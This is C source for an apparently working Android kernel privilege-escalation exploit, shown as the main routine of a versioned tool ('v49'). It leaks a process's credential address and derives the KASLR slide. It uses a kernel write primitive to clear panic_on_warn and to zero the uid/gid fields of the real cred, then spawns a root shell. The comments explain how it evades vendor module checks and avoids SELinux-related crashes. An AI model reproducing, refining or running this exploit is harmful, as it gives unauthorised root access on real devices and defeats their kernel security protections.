        if (!strcmp(mode, "shell"))
        {
            char *const av[] = {(char *)"sh", (char *)"-i", NULL};

            execve("/system/bin/sh", av, envp);
        }
        else
        {
            char *const av[] = {(char *)"sh", (char *)"-c",
                                (char *)"id; cat /proc/self/attr/current 2>/dev/null; "
                                        "echo '=== pstore ==='; "
                                        "for f in /sys/fs/pstore/*; do echo \"== $f ==\"; "
                                        "cat $f 2>&1; done 2>/dev/null | tail -150; "
                                        "echo '=== dmesg ==='; dmesg 2>&1 | tail -40; "
                                        "echo ROOT_SHELL_OK",
                                NULL};

            execve("/system/bin/sh", av, envp);
        }
    }
    logf("[-] shell exec failed errno=%d\n", errno);
    _exit(5);
}

/* The fake payload writes fixed-width uid/euid pairs and a five-entry
 * capability block, so only the two cred layouts the profiles ship are safe
 * to synthesize. */
static int fake_layout_supported(void)
{
    if (CRED_UID_OFF == 4)
        return CRED_REQ == 0xb0 && CRED_ALLOC == 0xc0;
    if (CRED_UID_OFF == 8)
        return CRED_REQ == 0xb8 && CRED_ALLOC == 0xc0;
    return 0;
}


/*
 * v37: crash evidence harvester.
 *
 * The child dies silently on this device and a panic wipes the kernel
 * ring buffer, so the only surviving trace is ramoops in pstore.  This
 * runs /system/bin/sh directly (popen()/system() would look for /bin/sh,
 * which Android does not have) and dumps it into the log.
 */
static void log_shell_out(const char *tag, const char *cmd)
{
    int p[2];
    pid_t pid;
    char buf[1024];
    ssize_t n;

    if (pipe(p) < 0)
    {
        logf("[%s] pipe failed\n", tag);
        return;
    }
    pid = fork();
    if (pid < 0)
    {
        logf("[%s] fork failed\n", tag);
        close(p[0]);
        close(p[1]);
        return;
    }
    if (pid == 0)
    {
        char *const av[] = {(char *)"sh", (char *)"-c", (char *)cmd, NULL};
        char *const envp[] = {
            (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
            (char *)"HOME=/", NULL};

        dup2(p[1], 1);
        dup2(p[1], 2);
        close(p[0]);
        close(p[1]);
        execve("/system/bin/sh", av, envp);
        _exit(127);
    }
    close(p[1]);
    logf("[%s] ----\n", tag);
    while ((n = read(p[0], buf, sizeof(buf))) > 0)
    {
        buf[n < (ssize_t)sizeof(buf) ? n : (ssize_t)sizeof(buf) - 1] = 0;
        logf("[%s] %s", tag, buf);
    }
    close(p[0]);
    waitpid(pid, NULL, 0);
}

static void harvest_crash_evidence(const char *why)
{
    logf("[evidence] harvesting crash evidence (%s)\n", why);
    log_shell_out("pstore",
                  "ls -l /sys/fs/pstore/ 2>&1; "
                  "for f in /sys/fs/pstore/*; do echo ===== $f =====; "
                  "cat $f 2>&1; done 2>/dev/null | tail -150");
    log_shell_out("lastkmsg", "cat /proc/last_kmsg 2>&1 | tail -80");
    /*
     * v48: the tail was useless once the ezm_eio spam filled the ring - the
     * v47 oops was 0.3 s outside the window.  Dump the whole ring to a file
     * on the device and grep the lines that matter, so the next run cannot
     * lose the oops again.
     */
    log_shell_out("dmesg-full",
                  "dmesg > /data/local/tmp/dmesg_full.log 2>&1; "
                  "wc -l < /data/local/tmp/dmesg_full.log 2>&1; "
                  "grep -n -E 'BUG|Oops|panic|Unable to handle|Call trace|"
                  "scheduling while atomic|CPU:|do_exit|rsc|vivo_cred|cred|"
                  "kill|timer_vivo' "
                  "/data/local/tmp/dmesg_full.log 2>&1 | tail -200");
    log_shell_out("dmesg-tail", "dmesg 2>&1 | tail -40");
    log_shell_out("logcatk", "logcat -b kernel -d 2>&1 | tail -80");
}

int main(int argc, char **argv)
{
    unsigned char *raw;
    int shell_mode = 0, leak_only = 0, ids_only = 0;
    char release[128] = {0};

    setvbuf(stdout, NULL, _IONBF, 0);
    /* A helper pipe can lose its reader when the system kills a target. */
    signal(SIGPIPE, SIG_IGN);

    g_kbuild = kbuild_current(release, sizeof(release));
    if (!g_kbuild)
    {
        logf("[-] unsupported kernel: %s\n",
             release[0] ? release : "(uname failed)");
        logf("[-] known builds:\n");
        kbuild_print_supported(stdout);
        return 1;
    }
    if (argc > 1 && !strcmp(argv[1], "build"))
    {
        logf("[+] running kernel: %s\n", release);
        kbuild_dump(g_kbuild, stdout);
        return 0;
    }
    logf("[+] v49 build %s\n", release);
    /* v37: the previous run's panic is still in ramoops; grab it first. */
    if (!g_fake_stage && !leak_only && !ids_only)
        harvest_crash_evidence("previous run");

    if (argc > 1 && !strcmp(argv[1], "wait"))
        return wait_child_main(argc > 2 ? argv[2] : "verify");

    if (argc > 1 && !strcmp(argv[1], "shell"))
        shell_mode = 1;
    if (argc > 1 && !strcmp(argv[1], "leak"))
        leak_only = 1;
    if (argc > 1 && !strcmp(argv[1], "ids"))
        ids_only = 1;
    if (argc > 1 && !strcmp(argv[1], "fake"))
        g_fake_stage = 1;
    if (g_fake_stage && !fake_layout_supported())
    {
        logf("[-] fake cred layout not supported: uid=%#x cred=%#llx/%#llx\n",
             CRED_UID_OFF, CRED_REQ, CRED_ALLOC);
        return 1;
    }

    raw = malloc(48u << 20);
    if (!raw)
        return 1;
    if (argc > 2 && !strcmp(argv[1], "cpu"))
        g_cpu = atoi(argv[2]);

    if (argv[0] && argv[0][0] == '\0')
        _exit(42);

    {
        struct rlimit rl;

        if (!getrlimit(RLIMIT_NOFILE, &rl))
        {
            rl.rlim_cur = rl.rlim_max;
            if (rl.rlim_cur > 65536)
                rl.rlim_cur = 65536;
            (void)setrlimit(RLIMIT_NOFILE, &rl);
        }
    }

    pin(g_cpu);
    logf("[+] pid=%d cpu=%d\n", getpid(), g_cpu);
    enable_events();
    kick_rss();
    usleep(50000);

    if (discover_page_types(raw) != 0)
        return 1;
    if (ids_only)
        return 0;

    /*
     * v42: the vote threshold was 4, which let a garbage base through
     * (one run got 62 votes for a bogus base, another got 487 for the
     * right one).  A wrong base poisons the sprayed page mapping, so
     * require a strong consensus and retry.
     */
    for (int a = 1; a <= 4 && !g_base; a++)
    {
        logf("[+] base calibration attempt %d/4\n", a);
        g_base = calibrate_base(raw, 64, &g_site0);
    }
    /*
     * v44: the KASLR slide comes from the calibration scan, no plant
     * needed, so panic_on_warn can be cleared by the very first plant.
     * That ordering is mandatory: timerqueue_del() opens with
     * WARN_ON_ONCE(RB_EMPTY_NODE(node)) and the fake cred plant is a
     * self-parent erase, which is exactly that condition.  This device
     * runs panic_on_warn=-1, so that WARN is a panic unless it is cleared
     * before the fake cred plant runs.
     */
    if (g_site0)
    {
        unsigned long long slide = 0, base = 0;

        if (slide_from_site(g_site0, &slide, &base))
        {
            g_slide = slide;
            g_img_base = base;
            g_slide_full = 1;
            logf("[+] slide=%#llx img_base=%#llx from the calibration "
                 "(site0=%#llx, full 64-bit)\n", g_slide, g_img_base, g_site0);
        }
        else
            logf("[!] calibration site0=%#llx yields no usable 64-bit slide "
                 "(low32=%#llx); static targets stay disabled\n",
                 g_site0, slide);
    }
    if (!g_base)
    {
        logf("[-] base calibration failed (no strong consensus)\n");
        return 1;
    }
    prefill_timers(PREFILL_TIMERS);

    if (g_fake_stage && write_root_runner() != 0)
    {
        logf("[-] cannot write /data/local/tmp/root_runner.sh\n");
        return 1;
    }

    pid_t C = -1;
    int go_fd = -1, st_fd = -1;
    unsigned long long R = leak_cred(raw, &C, &go_fd, &st_fd, shell_mode,
                                     &g_child_task);
    if (!R)
    {
        logf("[-] cred leak failed\n");
        return 1;
    }
    logf("[+] child=%d cred=%#llx target=%#llx\n", C, R, R + CRED_UID_OFF);
    if (leak_only)
    {
        close(go_fd);
        close(st_fd);
        kill(C, SIGKILL);
        waitpid(C, NULL, 0);
        logf("[+] leak-only run complete\n");
        return 0;
    }
    if (ensure_pool() != 0)
        return 1;
    ensure_raw();

    /*
     * v41: clear panic_on_warn BEFORE the first plant.
     *
     * The self parent erase inside a plant takes an RB_EMPTY_NODE WARN.
     * Upstream assumes the target kernel keeps panic_on_warn at 0 (true on
     * the GKI), and only clears it after the fake cred plant - too late if
     * this vendor kernel ships panic_on_warn=1, because the WARN of the
     * very first plant then becomes a panic and the tablet reboots in the
     * middle of the exploit.  The clearing write is a plant too, but of a
     * different target, so it does not take that WARN.
     */
    if (!g_fake_stage)
    {
        struct plant_res r;
        memset(&r, 0, sizeof(r));
        for (int a = 0; a < 3 && !r.ok; a++)
        {
            logf("[+] plant attempt %d/3\n", a + 1);
            run_plant(R + CRED_UID_OFF, 1, 0, &r, raw);
        }
        if (!r.ok)
            park_forever("no successful plant");
        /*
         * v44: no panic_on_warn and no selinux_state plant on the root
         * path.  The mode 0 plant does not take the RB_EMPTY_NODE WARN,
         * and the v19/v40 shell-domain root shell never needed permissive.
         * Both blind writes were unproven here and the panic_on_warn one
         * had the wrong address.
         */
    }
    else
    {
        struct plant_res fc;

        struct plant_res r0;

        if (!g_child_task)
            park_forever("child task not leaked");
        memset(&fc, 0, sizeof(fc));
        /*
         * v42: establish the KASLR slide with a mode 0 plant FIRST.
         *
         * The mode 2 (fake cred) plant takes an RB_EMPTY_NODE WARN - the
         * self parent erase.  On this vendor kernel panic_on_warn is -1,
         * so that WARN becomes a panic and the tablet reboots in the middle
         * of the exploit.  The mode 0 plant does not take that WARN (the
         * root path has been doing exactly this on every run without a
         * reboot), and it is what computes the slide - which is needed to
         * address panic_on_warn at all.  So the order must be:
         *   slide plant (mode 0) -> clear panic_on_warn -> fake cred plant
         */
        /*
         * v44: THIS MUST BE THE FIRST PLANT OF THE SESSION.
         *
         * timerqueue_del() starts with WARN_ON_ONCE(RB_EMPTY_NODE(node)).
         * The fake cred plant is a self-parent erase - the node's
         * __rb_parent_color has to be the fake cred address so that the
         * erase writes that address into task->cred - which is exactly
         * the RB_EMPTY_NODE condition, so that plant takes the WARN.  With
         * panic_on_warn=-1 that is a panic, so the WARN has to be gated by
         * the plant before it.  The slide comes from the calibration scan,
         * so no plant is needed before this one.
         *
         * v43 died here for a different reason: the profile's
         * panic_on_warn address was 12 bytes short (0x...a1fac0 instead of
         * 0x...a1fac0c), so this plant zeroed the second function pointer
         * of kvm_preempt_ops and the next context switch jumped to NULL.
         * panic_on_warn itself was never touched.
         */
        if (!g_slide_full)
        {
            logf("[-] no verified 64-bit KASLR slide; refusing to touch "
                 "static addresses\n");
            park_forever("no verified KASLR slide");
        }
        {
            const struct { const char *name; unsigned long long addr; }
            targets[] = {
                {"panic_on_warn", PANIC_ON_WARN_STATIC + g_slide},
            };

            for (size_t i = 0; i < sizeof(targets) / sizeof(targets[0]); i++)
            {
                if (!static_target_ok(targets[i].addr))
                {
                    logf("[-] static target %s=%#llx outside image "
                         "[%#llx,%#llx)\n", targets[i].name, targets[i].addr,
                         g_img_base, g_img_base + (96ULL << 20));
                    park_forever("static target out of the image range");
                }
                logf("[+] static target %s=%#llx ok\n", targets[i].name,
                     targets[i].addr);
            }
        }
        if (read_panic_on_warn() != 0)
        {
            if (stage_write(PANIC_ON_WARN_STATIC + g_slide, 0,
                            "panic_on_warn", raw, NULL))
                park_forever("panic_on_warn write failed");
            logf("[+] panic_on_warn cleared (first plant of the session)\n");
        }
        /*
         * v44: verify the clear before the fake cred plant.  If the write
         * missed, the next plant takes the RB_EMPTY_NODE WARN and
         * panic_on_warn is still -1, which reboots the tablet and eats the
         * log.  Parking here keeps the log on disk instead.
         */
        {
            int v = read_panic_on_warn();

            if (v == 0)
                logf("[+] panic_on_warn cleared and verified\n");
            else if (v == -2)
                logf("[!] panic_on_warn unreadable; the clear is unverified\n");
            else
                park_forever("panic_on_warn still set after the plant");
        }
        /*
         * v49: no selinux_state plant any more.
         *
         * v48 froze the tablet at exactly this plant, and v46/v47 both froze
         * ~30 s after it.  The 8 byte zero write at selinux_state+0 has to
         * clear the initialized flag as well as enforcing, and once that
         * flag is gone security_sid_to_context_core() reports "called before
         * initial load_policy" system wide - init's getpeercon() failed and
         * property writes started failing, which is what takes the device
         * down.
         *
         * It is not needed either: with the real cred patched in place the
         * child keeps its own SELinux sid, so the report pipe write takes
         * selinux_file_permission()'s sid == fsec->sid fast path, and the
         * worker execs /system/bin/sh as the shell domain.  The read-only
         * probe below is kept so the log still records the state.
         */
        logf("[ksu] selinux enforce=%d (left alone)\n",
             read_selinux_enforce());
        /*
         * v48: modify the child's REAL cred in place instead of forging one.
         *
         * v45-v47 all forged a cred inside a sprayed page and pointed
         * task->cred at it; every single time the child was killed on the
         * syscall exit path by a vendor module before it could report.
         * Forging trips at least five things a module can check: the cred is
         * not a cred_jar object, cred != real_cred, the LSM blob is not an
         * lsm_cred_cache object (v47 even reused the original blob and it
         * still died), usage is an absurd value - the write primitive can
         * only write 0 or a kernel pointer, so usage ends up as the low half
         * of the node address - and the key pointers are whatever we put
         * there.
         *
         * Editing the real cred sidesteps all of them: same slab, same blob,
         * same usage, cred == real_cred, and the only thing that changes is
         * the uid/gid family.  caps do not need forging either:
         * security/commoncap.c's handle_privileged_root() does
         *   new->cap_permitted = cap_combine(old->cap_bset, old->cap_inheritable)
         * and marks the set effective when euid == 0, so the worker's execve
         * inherits the bounding set, which is full for the adb shell.
         *
         * securebits is already 0 for the shell, so it is left alone: the 8
         * byte write at that offset would also clear the low half of
         * cap_inheritable.
         */
        {
            const struct { const char *what; unsigned long long off; }
            fields[] = {
                {"uid+gid", CRED_UID_OFF},
                {"suid+sgid", CRED_UID_OFF + 8},
                {"euid+egid", CRED_UID_OFF + 0x10},
                {"fsuid+fsgid", CRED_UID_OFF + 0x18},
            };

            for (size_t i = 0; i < sizeof(fields) / sizeof(fields[0]); i++)
            {
                if (stage_write(R + fields[i].off, 0, fields[i].what,
                                raw, NULL))
                    park_forever("in-place cred write failed");
            }
            logf("[+] real cred %#llx patched in place: uid/gid/suid/sgid/"
                 "euid/egid/fsuid/fsgid = 0\n", R);
        }
    }
    logf("[+] cred writes landed, waking child\n");

    if (write(go_fd, "A", 1) != 1)
        logf("[!] child wake write failed\n");
    close(go_fd);

    {
        struct child_report rep;
        struct pollfd pf = {.fd = st_fd, .events = POLLIN};
        ssize_t rn = -1;

        if (poll(&pf, 1, 10000) > 0)
            rn = read(st_fd, &rep, sizeof(rep));
        close(st_fd);
        if (rn == (ssize_t)sizeof(rep) && rep.magic == CHILD_MAGIC)
        {
            logf("[+] child report uid=%d euid=%d setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
                 rep.uid, rep.euid, rep.setuid_ret, rep.setuid_errno,
                 rep.ruid, rep.reuid, rep.rsuid);
            if (rep.setuid_ret != 0 || rep.reuid != 0)
                logf("[!] child did not reach euid 0\n");
        }
        else
        {
            logf("[!] child report missing (n=%zd)\n", rn);
            logf("[!] the child never reported: it died in or right after "
                 "the cred swap\n");
        }
    }

    {
        int st = 0;

        if (waitpid(C, &st, WNOHANG) == C)
        {
            logf("[+] child exit status=%#x (exited=%d code=%d)\n", st,
                 WIFEXITED(st) ? 1 : 0, WIFEXITED(st) ? WEXITSTATUS(st) : -1);
            if (!WIFEXITED(st))
                logf("[!] child died by signal %d\n", WTERMSIG(st));
        }
        /* v37: if the child never reported, the panic text is the answer. */
        if (g_fake_stage)
            harvest_crash_evidence("fake stage");
    }
    if (g_fake_stage)
        hold_forever();
    if (g_held)
        park_forever("root shell finished; failed-plant zombies are held");
    logf("[+] done\n");
    return 0;
}
